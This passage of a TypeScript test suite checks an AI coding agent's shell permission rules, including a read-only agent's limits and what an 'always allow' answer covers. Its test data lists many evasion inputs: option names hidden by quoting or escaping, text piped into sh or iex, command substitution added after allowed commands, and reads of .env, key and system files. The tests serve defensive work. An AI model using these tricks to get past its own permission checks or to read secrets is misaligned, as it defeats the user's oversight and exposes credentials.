      ...denied,
      // `$(<file)` reads a file without running a command. cmd has no such thing: in quotes it is text (below), and
      // without them it reads a file for the command's input.
      item.label === "cmd"
        ? ["git log $(<notes.txt)", `${UNREAD}git log $(<notes.txt)`]
        : ['git log "$(<notes.txt)"', "$(<notes.txt)"],
    ]) {
      it.live(`denies ${command} [${item.label}]`, () =>
        withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped()
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                expect(yield* fail({ command }, enforce(requests))).toBeInstanceOf(PermissionV1.DeniedError)
                expect(requests.find((r) => r.permission === "bash")?.patterns).toContain(pattern)
              }),
            )
          }),
        ),
      )
    }

    // Outside a git work tree git diff compares the two files whole, the way --no-index does.
    it.live(`denies git diff of two files outside a git work tree [${item.label}]`, () =>
      withShell(
        item,
        Effect.gen(function* () {
          const tmp = yield* tmpdirScoped()
          yield* Effect.promise(() => Bun.write(path.join(tmp, ".env"), "PLACEHOLDER=1"))
          yield* Effect.promise(() => Bun.write(path.join(tmp, "README.md"), "readme"))
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(yield* fail({ command: "git diff .env README.md" }, enforce(requests))).toBeInstanceOf(
                PermissionV1.DeniedError,
              )
              expect(requests.find((r) => r.permission === "bash")?.patterns).toContain(
                "git diff --no-index .env README.md",
              )
            }),
          )
        }),
      ),
    )

    // The rules compare the text of a command, and the shell makes other words of some text first.
    for (const item of shells.filter((item) => !PS.has(item.label) && Shell.name(item.shell) !== "cmd"))
      it.live(`lets a read-only agent run a command only with options written plainly [${item.label}]`, () =>
        withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            yield* Effect.promise(async () => {
              await Bun.write(path.join(tmp, "a.txt"), "a")
              await Bun.write(path.join(tmp, "b.txt"), "b")
              await Bun.$`git add -A && git -c user.name=x -c user.email=x@example.invalid commit -qm one`
                .cwd(tmp)
                .quiet()
              await Bun.write(path.join(tmp, "a.txt"), "c")
            })
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const ruleset = (yield* Agent.Service.use((svc) => svc.get("explore"))).permission
                const runs = Effect.fnUntraced(function* (command: string) {
                  const exit = yield* run(
                    { command },
                    {
                      ...ctx,
                      agent: "explore",
                      ask: (request) =>
                        Effect.sync(() => {
                          const rules = request.patterns.map((text) =>
                            Permission.evaluate(request.permission, text, ruleset),
                          )
                          if (rules.some((rule) => rule.action !== "allow"))
                            throw new PermissionV1.DeniedError({ ruleset })
                        }),
                    },
                  ).pipe(Effect.exit)
                  return [
                    command,
                    Exit.isSuccess(exit),
                    yield* Effect.promise(() => Bun.file(path.join(tmp, "out")).exists()),
                  ]
                })
                for (const command of [
                  ...["git diff", "git log -1", "git show"].flatMap((git) =>
                    [
                      "--out''put=out",
                      '--out"put"=out',
                      "--out\\put=out",
                      "\\--output=out",
                      '"--output"=out',
                      "--{out,}put=out",
                      "--outpu{t,}=out",
                      "$'--\\x6futput=out'",
                      '$"--output=out"',
                    ].map((option) => `${git} ${option}`),
                  ),
                  "git diff --no''-index a.txt b.txt",
                  "git diff --no-{index,x} a.txt b.txt",
                  "git diff --ext''-diff",
                  "for x in --out''put=out; do git log -1 $x; done",
                  "for x in --output=out; do git log -1 $x; done",
                  "git log -1 ${x:---out}put=out",
                  "git log -1 x$IFS''--output=out",
                  "git log -1 x$IFS--out''put=out",
                  "git log -1 2>/dev/null --out''put=out",
                  "git log -1 --out\\\nput=out",
                  "git log -1 <<END --out''put=out\nEND",
                  "git log -1 $(git log -1 --format=%s)",
                  "git log *",
                  "git diff''tool -y",
                  "for PATH in bin; do git log; done",
                  "for path in bin; do git log; done",
                  "for x in '$(date)'; do git log ${x@P}; done",
                ])
                  expect(yield* runs(command)).toEqual([command, false, false])
                for (const command of [
                  "git show HEAD~0",
                  "git log --oneline \\\n  --stat",
                  "git log -1 -- *.txt",
                  "for c in HEAD HEAD~0; do git show --stat $c; done",
                  "git show HEAD^0 --stat",
                  "git diff HEAD@{0}",
                  "git log -1 -- '*.ts'",
                  "git log --format='%h %s'",
                  'git log --format="%h %s" --since="2 weeks ago"',
                  "git log -S'a(b)' --grep='x|y'",
                  "git log -5 2>/dev/null",
                  "git show HEAD:a.txt",
                  "git status && git diff # what changed",
                  'for f in a.txt b.txt; do git log -1 -- "$f"; done',
                ])
                  expect(yield* runs(command)).toEqual([command, true, false])
              }),
            )
          }),
        ),
      )

    // Inside a git work tree git diff still compares two whole files once one of them lies outside the work tree git
    // starts in, so the explore agent's own rules must deny each of these before .env reaches it.
    it.live(`denies the explore agent git diff of whole files in a git project [${item.label}]`, () =>
      withShell(
        item,
        Effect.gen(function* () {
          const tmp = yield* tmpdirScoped({ git: true })
          const nested = path.join(tmp, "nested")
          const output = path.join(Truncate.DIR, `tool_${path.basename(tmp)}`)
          yield* Effect.promise(async () => {
            await Bun.write(path.join(tmp, ".env"), "PLACEHOLDER_SECRET=1")
            await Bun.write(path.join(tmp, "README.md"), "readme")
            await Bun.write(path.join(nested, "n.txt"), "n")
            await Bun.$`git init -q`.cwd(nested).quiet()
            await Bun.write(output, "earlier output")
            await Bun.write(path.join(Global.Path.tmp, ".keep"), "")
          })
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              const explore = yield* Agent.Service.use((svc) => svc.get("explore"))
              const ruleset = explore!.permission
              // The person approves only the prompts a case names; any other prompt fails the test.
              const decide = (
                requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">>,
                approve: readonly string[] = [],
              ) => ({
                ...ctx,
                agent: "explore",
                ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                  Effect.sync(() => {
                    requests.push(req)
                    const rules = req.patterns.map((pattern) => Permission.evaluate(req.permission, pattern, ruleset))
                    if (rules.some((rule) => rule.action === "deny")) throw new PermissionV1.DeniedError({ ruleset })
                    if (rules.some((rule) => rule.action === "ask") && !req.patterns.every((p) => approve.includes(p)))
                      throw new Error(`unexpected prompt: ${req.patterns}`)
                  }),
              })
              const env = typed(path.join(tmp, ".env"))
              const readme = typed(path.join(tmp, "README.md"))
              for (const [command, workdir] of [
                // A tool-output file and a whitelisted directory lie outside the work tree.
                [`git diff ${typed(output)} .env`, undefined],
                [`git diff ${typed(Truncate.DIR)} .`, undefined],
                // Run from a directory outside any work tree, by workdir or by cd.
                [`git diff ${env} ${readme}`, Global.Path.tmp],
                [`cd ${typed(Global.Path.tmp)} && git diff ${env} ${readme}`, undefined],
                ["git diff -- -a -b", Global.Path.tmp],
                // A nested repository's work tree ends at its own root, and a .git directory has none.
                ["git diff ../.env n.txt", nested],
                ["git diff ../.env HEAD", path.join(tmp, ".git")],
                // The shell decides where these point, so the scan cannot show them inside.
                ['git diff "$HOME/.env" README.md', undefined],
                ["git diff ~root/.profile README.md", undefined],
              ] as const) {
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const exit = yield* run({ command, workdir }, decide(requests)).pipe(Effect.exit)
                const err = Exit.isFailure(exit) ? Cause.squash(exit.cause) : undefined
                if (!(err instanceof PermissionV1.DeniedError))
                  throw new Error(
                    `${command} (workdir ${workdir ?? "-"}) was not denied: ${Exit.isSuccess(exit) ? exit.value.output : String(err)}`,
                  )
                expect(
                  requests.find((r) => r.permission === "bash")?.patterns.some((p) => p.includes("--no-index")),
                ).toBe(true)
              }
              // Paths git sees inside its work tree still diff without a --no-index prompt, a nested repository's own
              // included. Naming .env still asks under read, as `cat .env` does.
              for (const [command, workdir, approve] of [
                ["git diff", undefined, []],
                ["git diff HEAD -- README.md", undefined, []],
                [`git diff ${readme} .env`, undefined, [".env"]],
                ["git diff n.txt", nested, []],
              ] as const) {
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const result = yield* run({ command, workdir }, decide(requests, approve))
                expect(result.output).not.toContain("PLACEHOLDER_SECRET")
                expect(requests.flatMap((r) => r.patterns).some((p) => p.includes("--no-index"))).toBe(false)
                expect(requests.filter((r) => r.permission === "read").flatMap((r) => r.patterns)).toEqual([...approve])
              }
            }),
          )
        }),
      ),
    )

    for (const command of ["git diff main", "git log -5"]) {
      it.live(`allows ${command} [${item.label}]`, () =>
        withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const result = yield* run({ command }, enforce(requests))
                expect(requests.map((r) => r.patterns)).toEqual([[command]])
                expect(result.metadata.exit).toEqual(expect.any(Number))
              }),
            )
          }),
        ),
      )
    }

    it.live(`always-allow covers only the exact statement [${item.label}]`, () =>
      withShell(
        item,
        Effect.gen(function* () {
          const tmp = yield* tmpdirScoped()
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(yield* fail({ command: "export X=1; git status" }, capture(requests, err))).toMatchObject({
                message: err.message,
              })
              expect(requests[0]?.patterns).toContain("export X=1")
              expect(requests[0]?.always).toEqual(["export X=1; git status"])
            }),
          )
        }),
      ),
    )
  }
})

describe("tool.shell what always-allow saves", () => {
  type Request = Omit<PermissionV1.Request, "id" | "sessionID" | "tool">
  // What a command asks before it would run, up to the shell's own question.
  const asks = Effect.fn("ShellToolTest.asks")(function* (
    command: string,
    more: Partial<Pick<Tool.Context, "agent" | "manual">> = {},
  ) {
    const requests: Request[] = []
    const ask = (request: Request) =>
      Effect.sync(() => {
        requests.push(request)
        if (request.permission === "bash") throw new Error("stop after permission")
      })
    yield* fail({ command }, { ...ctx, ...more, ask })
    return requests
  })
  const inEach = (
    names: readonly ("bash" | "zsh" | "pwsh" | "cmd")[],
    self: (name: string) => Effect.Effect<void, unknown, ShellTestServices>,
  ) =>
    Effect.forEach(names, (name) =>
      Effect.gen(function* () {
        for (const item of yield* scanShells(name))
          yield* withShell(
            item,
            Effect.gen(function* () {
              yield* runIn(yield* tmpdirScoped({ git: true }), self(name))
            }),
          )
      }),
    )
  const allow = (pattern: string) => ({ permission: "bash", pattern, action: "allow" as const })
  // The permissions a command still asks for with these patterns saved, which are only the shell's (Permission's own
  // tests say how it reads `fed` and `exact`).
  const left = (requests: Request[], saved: readonly string[]) =>
    requests
      .filter((request) => {
        if (request.metadata.fed === true) return true
        const line = PermissionPolicy.whole(request)
        if (line !== undefined) return /[*?]/.test(line) || !saved.includes(line)
        return request.patterns.some(
          (pattern) => Permission.evaluate(request.permission, pattern, saved.map(allow)).action === "ask",
        )
      })
      .map((request) => request.permission)
  const stops = (requests: Request[], saved: readonly string[]) => left(requests, saved).length > 0

  // Each command, what Allow always saves for it, and commands that ask with that saved.
  const cases = [
    { command: "git status", always: ["git status *"], asks: ["git push", "git statusx", "git status; touch x"] },
    { command: "git log -1", always: ["git log -1"], asks: ["git log -2", "git log"] },
    {
      command: "npm test",
      always: ["npm test"],
      asks: ["npm test -- x", "npm publish", "cd src && npm test", "npm test > out.txt", 'npm test && npm test "$A"'],
    },
    { command: "cd src && npm test", always: ["cd src && npm test"], asks: ["npm test", "cd lib && npm test"] },
    { command: "cd . && npm test", always: ["npm test"], asks: ["cd src && npm test"] },
    { command: "npm test 2>&1", always: ["npm test 2>&1"], asks: ["npm test"] },
    { command: "ls && npm test", always: ["ls *", "npm test"], asks: ["ls && npm start"] },
    // A variable set for a command, a command inside it and a file it writes are part of what was read.
    { command: "A=1 ls", always: ["A=1 ls"], asks: ["A=2 ls", "ls"] },
    { command: "echo $(date)", always: ["echo $(date)"], asks: ["echo $(date -u)", "echo x"] },
    { command: "ls > out.txt", always: ["ls > out.txt"], asks: ["ls > other.txt", "ls"] },
    { command: "ls 2>/dev/null", always: ["ls 2>/dev/null"], asks: ["ls"] },
    // `*` and `?` stand for any characters in a rule.
    { command: "bash -c 'ls *'", always: [], asks: ["bash -c 'ls *'"] },
    { command: "bash -c 'ls ?'", always: [], asks: ["bash -c 'ls ?'"] },
    { command: "export A=*", always: [], asks: ["export A=1"] },
    { command: "f() { ls *; }", always: [], asks: ["f() { ls *; }"] },
    { command: 'ls "$(<a.txt)"', always: ['ls "$(<a.txt)"'], asks: ['ls "$(<b.txt)"'] },
    // The parts of a pipe belong together.
    { command: "npm test | tail -n 5", always: ["npm test", "tail -n 5"], asks: ["npm test | tail -n 6", "npm start"] },
    { command: "cat a.txt | grep x | wc -l", always: ["cat a.txt", "grep x", "wc -l"], asks: ["cat b.txt"] },
    { command: "cat <<EOF\nhi\nEOF", always: ["cat <<EOF\nhi\nEOF"], asks: ["cat a.txt"] },
  ]
  it.live(
    "a command that only prints with any arguments, any other as written",
    () =>
      inEach(["bash", "zsh"], (name) =>
        Effect.gen(function* () {
          for (const item of cases) {
            const always = (yield* asks(item.command)).at(-1)!.always
            expect([name, item.command, always]).toEqual([name, item.command, item.always])
            for (const other of item.asks)
              expect([name, item.command, other, stops(yield* asks(other), always)]).toEqual([
                name,
                item.command,
                other,
                true,
              ])
          }
        }),
      ),
    60_000,
  )

  // What a program does with its input is not in the text of the line.
  const fed = [
    "echo ls | sh",
    "echo ls | sudo sh",
    "echo a.txt | xargs cat",
    "ls | tee list.txt",
    "ls | (cd src; sh)",
    "ls | while read name; do echo $name; done",
    "ls | if true; then sh; fi",
    "ls |& sh",
    "ls > >(sh)",
    "sh <<EOF\nls\nEOF",
    "cat <<EOF | sh\nls\nEOF",
    "sh <<< ls",
    "sh < build.sh",
    "exec < build.sh; sh",
    "sh <&3",
    "coproc sh",
  ]
  it.live(
    "nothing where another part of the line or a file gives a program its input, and no saved answer covers it",
    () =>
      inEach(["bash", "zsh"], (name) =>
        Effect.gen(function* () {
          for (const command of fed) {
            const request = (yield* asks(command)).at(-1)!
            expect([name, command, request.always, request.metadata.fed]).toEqual([name, command, [], true])
          }
        }),
      ),
    60_000,
  )

  it.live(
    "under PowerShell the cmdlets that only print with any arguments, any other command as written",
    () =>
      inEach(["pwsh"], () =>
        Effect.gen(function* () {
          for (const [command, always] of [
            ["Get-ChildItem -Name src", ["Get-ChildItem *"]],
            ["Get-ChildItem -Recurse src", ["Get-ChildItem -Recurse src"]],
            ["Remove-Item -Recurse tmp", ["Remove-Item -Recurse tmp"]],
            ["docker-compose up", ["docker-compose up"]],
            ["ts-node build.ts", ["ts-node build.ts"]],
            ["Import-Module ./build.psm1", ["Import-Module ./build.psm1"]],
            ["Set-Alias a b", ["Set-Alias a b"]],
            ["Get-Content a.txt | Select-String x", ["Get-Content a.txt", "Select-String x"]],
            ["Get-Content a.txt | Invoke-Expression", []],
            ["'ls' | iex", []],
            ["Get-ChildItem | ForEach-Object { $_.Name }", []],
            ["Get-Content a.txt | sh", []],
          ] as const)
            expect([command, (yield* asks(command)).at(-1)!.always]).toEqual([command, [...always]])
          for (const name of BashArity.CMDLETS)
            for (const ending of [
              "; ni x",
              " | iex",
              "\nni x",
              " (ni x)",
              " $(ni x)",
              " > x.txt",
              " @(ni x)",
              " { ni x }",
              ' "$(ni x)"',
              " -Path (ni x)",
              " -Path:$(ni x)",
              " a.txt, (ni x)",
              " @{ a = (ni x) }",
              " | % { ni x }",
              " &(ni x)",
            ])
              expect([name + ending, stops(yield* asks(name + ending), [`${name} *`])]).toEqual([name + ending, true])
        }),
      ),
    60_000,
  )

  // cmd looks for a program in the current folder before it looks anywhere else, and `echo` is its own.
  it.live("under cmd only its own echo is saved with any arguments, and answered so", () =>
    inEach(["cmd"], () =>
      Effect.gen(function* () {
        const saved = [...BashArity.ANY].map((name) => `${name} *`)
        for (const command of ["ls src", "cat a.txt", "grep x a.txt", "git status --short", "echo x && ls src"]) {
          const requests = yield* asks(command)
          expect([command, requests.at(-1)!.always]).toEqual([command, [command]])
          expect([command, stops(requests, saved), stops(requests, [command])]).toEqual([command, true, false])
        }
        const echo = yield* asks("echo x")
        expect(echo.at(-1)!.always).toEqual(["echo *"])
        expect(stops(echo, saved)).toBe(false)
      }),
    ),
  )

  // For every command that is saved with any arguments: what can follow it and do more than print is asked for.
  const endings = [
    "; touch x",
    " && touch x",
    " || touch x",
    " & touch x",
    "\ntouch x",
    " | sh",
    " | tee x",
    " $(touch x)",
    ' "$(touch x)"',
    " `touch x`",
    " <(touch x)",
    " > >(touch x)",
    " ${A:-$(touch x)}",
    " <<EOF\n$(touch x)\nEOF",
    " > x.txt",
    " >> x.txt",
    " &> x.txt",
    " > ../x.txt",
  ]
  it.live(
    "a command saved with any arguments still asks for what follows it",
    () =>
      inEach(["bash", "zsh"], (name) =>
        Effect.gen(function* () {
          for (const command of BashArity.ANY)
            for (const ending of name === "zsh" ? [...endings, " =(touch x)", " *(e:'touch x':)"] : endings)
              expect([name, command + ending, stops(yield* asks(command + ending), [`${command} *`])]).toEqual([
                name,
                command + ending,
                true,
              ])
        }),
      ),
    120_000,
  )

  it.live("the secrets files a command reads by name, and none for a name with a wildcard", () =>
    inEach(["bash", "zsh"], () =>
      Effect.gen(function* () {
        for (const [command, pattern, always] of [
          ["cat .env", ".env", [".env"]],
          ["cat */.env", "*/.env", []],
        ] as const) {
          const requests: Request[] = []
          yield* fail(
            { command },
            {
              ...ctx,
              ask: (request) =>
                Effect.sync(() => {
                  requests.push(request)
                  if (request.permission === "read") throw new Error("stop after permission")
                }),
            },
          )
          expect(requests.at(-1)).toMatchObject({ permission: "read", patterns: [pattern], always: [...always] })
        }
      }),
    ),
  )

  // Saved with any arguments, a command that prints files still asks for one outside the repository and for a file with
  // secrets.
  it.live(
    "a saved command still asks where it may read past the repository, and for a file with secrets",
    () =>
      inEach(["bash", "zsh", "pwsh"], (name) =>
        Effect.gen(function* () {
          const { directory } = yield* InstanceState.context
          const outside = yield* tmpdirScoped()
          yield* Effect.promise(async () => {
            await Bun.write(path.join(directory, ".env"), "KEY=1\n")
            await Bun.write(path.join(directory, "src/notes.txt"), "notes\n")
            for (const file of ["server.key", "src/credentials"]) await Bun.write(path.join(directory, file), "x\n")
            await Bun.write(path.join(outside, "away.txt"), "away\n")
            await fs.symlink(path.join(directory, ".env"), path.join(directory, "envlink"))
            await fs.symlink(path.join(outside, "away.txt"), path.join(directory, "filelink"))
            await fs.symlink(outside, path.join(directory, "dirlink"))
          })
          const commands =
            name === "pwsh"
              ? [
                  "Get-Content",
                  "Get-Content -Path",
                  "Get-Content -LiteralPath",
                  "Select-String KEY",
                  "Select-String -Pattern KEY -Path",
                  "Select-String -Pattern KEY -LiteralPath",
                ]
              : ["cat", "head", "head -n 3", "tail", "grep KEY", "grep -n '^K.*'", "grep -in KEY src/notes.txt"]
          const asked = Effect.fnUntraced(function* (command: string, saved: readonly string[]) {
            const requests: Request[] = []
            yield* run(
              { command },
              { ...ctx, ask: (request: Request) => Effect.sync(() => void requests.push(request)) },
            )
            return left(requests, saved)
          })
          for (const command of commands) {
            const first = (yield* asks(`${command} src/notes.txt`)).at(-1)!.always
            expect([name, command, first]).toEqual([name, command, [`${command.split(" ")[0]} *`]])
            const files = [
              // PowerShell writes its drives of variables and functions with a `:` too (`Env:`), and to bash a `\` is
              // no part of a name. So with a full path of Windows a line is not of plain words, and only its own answer
              // counts for it.
              ...["src/notes.txt", "./src/notes.txt", path.join(directory, "src/notes.txt"), "new.txt"].map((file) => ({
                file,
                asks: file.includes(":") ? ["bash"] : [],
              })),
              ...[".env", "./.env", "envlink", "server.key", "src/credentials"].map((file) => ({
                file,
                asks: ["read"],
              })),
              ...[
                path.join(outside, "away.txt"),
                "../away.txt",
                "filelink",
                "dirlink/away.txt",
                "src/../../away.txt",
                '"$FILE"',
                "src/*.txt",
                "~/away.txt",
              ].map((file) => ({ file, asks: expect.arrayContaining(["bash"]) })),
            ]
            // Each line starts its shell, which takes PowerShell a while.
            const found = yield* Effect.forEach(
              files,
              ({ file }) => asked(`${command} ${file}`, first).pipe(Effect.map((asks) => ({ file, asks }))),
              { concurrency: 6 },
            )
            expect([name, command, found]).toEqual([name, command, files])
          }
        }),
      ),
    120_000,
  )

  it.live(
    "a command that may read past the repository, only as written",
    () =>
      inEach(["bash", "zsh"], (name) =>
        Effect.gen(function* () {
          for (const [command, always] of [
            ["cat ../a.txt", ["cat ../a.txt"]],
            ['cat "$A" && ls', ['cat "$A" && ls']],
            ["cat src/*.txt", []],
            ["cat {a,b}.txt", ["cat {a,b}.txt"]],
            ["cd src && ls", ["cd src && ls"]],
            ["grep -r KEY src", ["grep -r KEY src"]],
            ["grep -f words.txt a.txt", ["grep -f words.txt a.txt"]],
            ["grep -e KEY a.txt", ["grep -e KEY a.txt"]],
            ["grep -- KEY a.txt", ["grep -- KEY a.txt"]],
            ["ls ~", ["ls ~"]],
            // These open no file, whatever their words are.
            ["echo ../a.txt", ["echo *"]],
            ["git status", ["git status *"]],
          ] as const) {
            const request = (yield* asks(command)).at(-1)!
            expect([name, command, request.always]).toEqual([name, command, [...always]])
          }
        }),
      ),
    60_000,
  )

  // One line for each option that names a file, joined to it and on its own, cut short, and for those that go through a
  // folder.
  const reaching = [
    "grep -f list a.txt",
    "grep -flist a.txt",
    "grep -nf list a.txt",
    "grep --file=list a.txt",
    "grep --file list a.txt",
    "grep --fi list a.txt",
    "grep --exclude-from=list KEY a.txt",
    "grep --exclude-from list KEY a.txt",
    "grep --recursive KEY src",
    "grep --directories=recurse KEY src",
    "grep -R KEY src",
    "wc --files0-from=list",
    "wc --files0-from list",
    "wc --files0 list",
    "ls -R src",
    "ls -laR src",
    "ls --recursive src",
    // An option the scan does not know.
    "cat --any=list",
    "grep --any ../list KEY a.txt",
    "head --any=../list",
    "tail -n5 --any=/list",
  ]
  it.live(
    "a command with an option that may name a file or go through a folder, only as written",
    () =>
      inEach(["bash", "zsh"], (name) =>
        Effect.gen(function* () {
          for (const command of reaching) {
            const request = (yield* asks(command)).at(-1)!
            expect([name, command, request.always, request.metadata.exact]).toEqual([name, command, [command], command])
          }
          // `grep` and `wc` without them, and options that only change how something is printed.
          for (const command of ["grep -n -A 3 KEY a.txt", "wc -l a.txt", "cut -d: -f1 a.txt", "ls -la --all src"]) {
            const request = (yield* asks(command)).at(-1)!
            expect([name, command, request.always]).toEqual([name, command, [`${command.split(" ")[0]} *`]])
          }
        }),
      ),
    60_000,
  )

  it.live(
    "under PowerShell a cmdlet with an option that may go through a folder or has its value joined, only as written",
    () =>
      inEach(["pwsh"], () =>
        Effect.gen(function* () {
          for (const command of [
            "Get-Content -Path:../a.txt",
            "Get-Content -LiteralPath:../a.txt",
            "Get-Content -LiteralPath ../a.txt",
            "Get-Content -Path ../a.txt",
            "Get-ChildItem -rec src",
            "Get-ChildItem -s src",
            "Get-ChildItem -Depth 2 src",
            "Get-ChildItem -FollowSymlink src",
          ]) {
            const request = (yield* asks(command)).at(-1)!
            expect([command, request.always, request.metadata.exact]).toEqual([command, [command], command])
          }
        }),
      ),
    60_000,
  )

  // Each of these with every listed command and `npm test` saved.
  const saved = [...BashArity.ANY].map((name) => `${name} *`).concat("npm test")
  const more = [
    // Loops and other statements around a command, and a test before it.
    "for PATH in bin; do cat a; done",
    "for PATH in bin; do git status; done",
    "select PATH in bin; do cat a; done",
    "for x in '$(date)'; do echo ${x@P}; done",
    "for x in '$(date)'; do git status ${x@P}; done",
    "for x in 'a[$(date)]'; do echo $((x)); done",
    "for x in 'a[$(date)]'; do echo ${y:x}; done",
    "for x in -r; do grep $x KEY .; done",
    "while cat a; do cat a; done",
    "if cat a; then cat b; fi",
    "case x in x) cat a;; esac",
    "{ cat a; }",
    "(cat a)",
    "! cat a",
    "[[ -v 'a[$(date)]' ]]; echo a",
    "[[ 'a[$(date)]' -eq 1 ]]; echo a",
    "[[ -f a ]] && cat a",
    // Words the shell makes something else of.
    "echo ${a:='$(date)'} ${a@P}",
    "echo $((a['$(date)']))",
    "echo ${a['$(date)']}",
    "echo /etc/*",
    "echo ~/.*",
    "dirname /etc/*",
    "echo $HOME",
    "echo é",
    "cat a\u00a0",
    "grep {root,/etc/hosts}",
    "grep {-r,KEY} .",
    "grep /etc/host*",
    "grep *",
    "grep ~/.config/a",
    'grep "${x:--r}" KEY .',
    "grep ${x:=root /etc/hosts}",
    "grep -n\\\nr KEY .",
    "cat .e\\\nnv",
    "echo a # b",
    "cat a &",
    // A changed folder, for a command that opens no file too.
    "cd src && git status",
    "cd src && pwd",
    "pushd src; git status",
    "cd src && npm test",
    "cd src; npm test",
    "git status 2>&1",
  ]
  const same = [
    "git status",
    "git status -sb",
    "grep -n foo src/a.ts",
    "grep -n 'foo bar' src/a.ts",
    "cat a.txt | head -20",
    "ls src && pwd",
    "ls src; cat a.txt || echo none",
    "npm test && git status",
    "npm test | tail -5",
    "cd . && npm test",
    'echo "a (b) * #"',
  ]
  it.live(
    "a saved answer counts only for a line of plain words",
    () =>
      inEach(["bash", "zsh"], () =>
        Effect.gen(function* () {
          const { directory } = yield* InstanceState.context
          const stopped = Effect.fnUntraced(function* (lines: readonly string[]) {
            const found: string[] = []
            for (const line of lines) if (stops(yield* asks(line), saved)) found.push(line)
            return found
          })
          expect(yield* stopped(more)).toEqual(more)
          const full = typed(directory)
          // As Git Bash writes a folder of Windows itself.
          const mounted = full.replace(/^([A-Za-z]):/, (_, drive: string) => `/${drive.toLowerCase()}`)
          for (const folder of [full, mounted])
            expect(yield* stopped([...same, `cd ${folder} && npm test`, `cd ${folder}; npm test`])).toEqual([])
          for (const folder of [`${full}/src`, `${mounted}/src`, path.posix.dirname(full), "/tmp"])
            expect(yield* stopped([`cd ${folder} && npm test`])).toEqual([`cd ${folder} && npm test`])
        }),
      ),
    120_000,
  )

  it.live(
    "under PowerShell a saved answer counts only for a line of plain words",
    () =>
      inEach(["pwsh"], () =>
        Effect.gen(function* () {
          const { directory } = yield* InstanceState.context
          const lines = [
            "Write-Output \u201ca\u201d",
            "Write-Output 'a\u2019 ; Get-Date ; \u2018b'",
            `cd ${path.join(directory, "src")}; Get-Location`,
            "Get-Content \u2013LiteralPath a.txt",
            "Get-ChildItem \u2013Recurse",
            "foreach ($p in 1) { Get-Content a.txt }",
            "Set-Location src; Get-Location",
            // PowerShell joins these to one word.
            "Get-Content .'e'nv",
            "Get-Content .'.'/x",
            'Get-Content src/"a.txt"',
          ]
          const names = ["Get-ChildItem", "Get-Content", "Get-Location", "Select-String", "Write-Output"]
          const cmdlets = names.map((name) => `${name} *`)
          const stopped: string[] = []
          for (const line of [
            ...lines,
            "Get-Content a.txt | Select-String x",
            "Get-ChildItem -Name src; Get-Location",
            "Get-Content 'a b.txt' -Tail 5",
            `cd ${directory}; Get-Location`,
          ])
            if (stops(yield* asks(line), cmdlets)) stopped.push(line)
          expect(stopped).toEqual(lines)
        }),
      ),
    60_000,
  )

  it.live("a line of many spaces is read in time", () =>
    inEach(["bash"], () =>
      Effect.gen(function* () {
        const start = performance.now()
        yield* asks(`cat a${" ".repeat(100_000)}b`)
        expect(performance.now() - start).toBeLessThan(5_000)
      }),
    ),
  )

  it.live("under cmd a saved answer counts only for a line of plain words", () =>
    inEach(["cmd"], () =>
      Effect.gen(function* () {
        const { directory } = yield* InstanceState.context
        const lines = [
          "echo 'x & ver'",
          "echo 'a | ver'",
          "echo %PATH:~0,1%",
          "echo a^b",
          "cd.. && echo c",
          `cd ${path.join(directory, "src")} && echo c`,
        ]
        const stopped: string[] = []
        for (const line of [...lines, 'echo "a b" & echo c', 'echo "a b" && echo c', `cd ${directory} && echo c`])
          if (stops(yield* asks(line), saved)) stopped.push(line)
        expect(stopped).toEqual([...lines, 'echo "a b" & echo c'])
      }),
    ),
  )

  it.live("a command in another folder of the repository, with that folder", () =>
    inEach(["bash", "zsh"], () =>
      Effect.gen(function* () {
        const { directory } = yield* InstanceState.context
        yield* Effect.promise(() => fs.mkdir(path.join(directory, "src")))
        const requests: Request[] = []
        const ask = (request: Request) => Effect.sync(() => void requests.push(request))
        for (const command of ["npm test", "git status"]) {
          yield* run({ command, workdir: "src" }, { ...ctx, ask })
          const request = requests.pop()!
          expect(request.patterns).toEqual([command])
          expect(request.always).toEqual([`(in src) ${command}`])
          expect(PermissionPolicy.asked(request)).toEqual([`(in src) ${command}`])
          expect(stops([request], saved)).toBe(true)
          yield* run({ command, workdir: directory }, { ...ctx, ask })
          expect(stops([requests.pop()!], saved)).toBe(false)
        }
      }),
    ),
  )

  it.live("a test asks where bash works out more than its words", () =>
    inEach(["bash", "zsh"], () =>
      Effect.gen(function* () {
        const requests: Request[] = []
        const patterns = Effect.fnUntraced(function* (command: string) {
          requests.length = 0
          yield* run({ command }, { ...ctx, ask: (request: Request) => Effect.sync(() => void requests.push(request)) })
          return requests.flatMap((request) => request.patterns)
        })
        for (const command of [
          "[[ -v 'a[$(date)]' ]]",
          "[[ 'a[$(date)]' -eq 1 ]]",
          "[[ $A == b ]]",
          "((A=1))",
          "for ((A;A<2;A++)); do [ -f a.txt ]; done",
          "for x in 'a[$(date)]'; do [[ x -eq 1 ]]; done",
        ])
          expect([command, (yield* patterns(command)).length]).toEqual([command, 1])
        expect(yield* patterns("case $((a['$(date)'])) in *) ;; esac")).toEqual([
          "case $((a['$(date)'])) in *) ;; esac",
        ])
        expect(yield* patterns("[ -f a.txt ]")).toEqual([])
        expect(yield* patterns("[[ ! -d src ]] && ls")).toEqual(["ls"])
      }),
    ),
  )

  it.live(
    "in Manual a command of the shell itself, only as written",
    () =>
      inEach(["bash", "zsh"], () =>
        Effect.gen(function* () {
          const saved = Effect.fnUntraced(function* (command: string) {
            const requests = yield* asks(command, { manual: () => Effect.succeed(true) })
